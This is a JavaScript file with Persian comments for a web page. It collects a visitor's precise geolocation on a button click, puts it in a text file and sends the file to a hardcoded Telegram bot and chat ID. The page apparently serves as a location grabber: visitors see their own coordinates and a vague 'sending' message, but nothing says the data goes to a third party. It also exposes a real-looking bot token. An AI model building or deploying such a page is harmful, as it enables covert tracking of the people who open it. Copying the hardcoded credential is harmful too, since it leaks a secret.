// تنظیمات ربات تلگرام - این مقادیر را جایگزین کنید
const BOT_TOKEN = '8127669044:AAG3_A9pDnhetyXdMkp2DuDbeHqKLx55xfg'; // توکن ربات خود را وارد کنید
const CHAT_ID = '7332002517'; // آیدی عددی چت خود را وارد کنید

// دریافت عناصر DOM
const getLocationBtn = document.getElementById('getLocationBtn');
const statusDiv = document.getElementById('status');
const locationInfoDiv = document.getElementById('locationInfo');

// تابع نمایش وضعیت
function showStatus(message, type) {
    statusDiv.textContent = message;
    statusDiv.className = 'status ' + type;
}

// تابع نمایش اطلاعات موقعیت مکانی
function showLocationInfo(data) {
    locationInfoDiv.textContent = data;
    locationInfoDiv.classList.add('show');
}

// تابع ایجاد فایل متنی
function createLocationFile(latitude, longitude, accuracy, timestamp) {
    const date = new Date(timestamp);
    const persianDate = date.toLocaleDateString('fa-IR');
    const persianTime = date.toLocaleTimeString('fa-IR');
    
    const content = `موقعیت مکانی شما
------------------
عرض جغرافیایی: ${latitude}
طول جغرافیایی: ${longitude}
دقت: ${accuracy} متر
تاریخ: ${persianDate}
ساعت: ${persianTime}
------------------
این اطلاعات در تاریخ ${persianDate} و ساعت ${persianTime} دریافت شده است.`;
    
    return new File([content], `location_${Date.now()}.txt`, { type: 'text/plain' });
}

// تابع ارسال فایل به تلگرام
async function sendToTelegram(file, locationData) {
    const formData = new FormData();
    formData.append('chat_id', CHAT_ID);
    formData.append('document', file);
    formData.append('caption', `📍 موقعیت مکانی جدید\nعرض: ${locationData.latitude}\nطول: ${locationData.longitude}`);

    try {
        showStatus('در حال ارسال  اطلاعات...', 'info');
        
        const response = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendDocument`, {
            method: 'POST',
            body: formData
        });

        const result = await response.json();

        if (result.ok) {
            showStatus('فایل با موفقیت ارسال شد ✅', 'success');
        } else {
            throw new Error(result.description || 'خطا');
        }
    } catch (error) {
        console.error('Error sending to Telegram:', error);
        showStatus('❌ خطا در ارسال : ' + error.message, 'error');
    }
}

// تابع دریافت موقعیت مکانی
function getLocation() {
    if (!navigator.geolocation) {
        showStatus('❌ مرورگر شما از قابلیت موقعیت مکانی پشتیبانی نمی‌کند', 'error');
        return;
    }

    showStatus('⏳ در حال دریافت موقعیت مکانی...', 'info');
    getLocationBtn.disabled = true;

    navigator.geolocation.getCurrentPosition(
        // موفقیت در دریافت موقعیت
        async (position) => {
            const latitude = position.coords.latitude;
            const longitude = position.coords.longitude;
            const accuracy = position.coords.accuracy;
            const timestamp = position.timestamp;

            // نمایش اطلاعات موقعیت مکانی
            const locationText = `عرض جغرافیایی: ${latitude}\nطول جغرافیایی: ${longitude}\nدقت: ${accuracy} متر`;
            showLocationInfo(locationText);

            // ایجاد فایل متنی
            const file = createLocationFile(latitude, longitude, accuracy, timestamp);
            
            // ارسال به تلگرام
            await sendToTelegram(file, { latitude, longitude });

            getLocationBtn.disabled = false;
        },
        // خطا در دریافت موقعیت
        (error) => {
            getLocationBtn.disabled = false;
            
            let errorMessage = '';
            switch(error.code) {
                case error.PERMISSION_DENIED:
                    errorMessage = '❌ دسترسی به موقعیت مکانی رد شد. لطفاً دسترسی را در مرورگر خود فعال کنید.';
                    break;
                case error.POSITION_UNAVAILABLE:
                    errorMessage = '❌ اطلاعات موقعیت مکانی در دسترس نیست.';
                    break;
                case error.TIMEOUT:
                    errorMessage = '❌ زمان دریافت موقعیت مکانی به پایان رسید.';
                    break;
                default:
                    errorMessage = '❌ خطای ناشناخته در دریافت موقعیت مکانی.';
            }
            
            showStatus(errorMessage, 'error');
        },
        {
            enableHighAccuracy: true,
            timeout: 30000,
            maximumAge: 0
        }
    );
}

// رویداد کلیک دکمه
getLocationBtn.addEventListener('click', getLocation);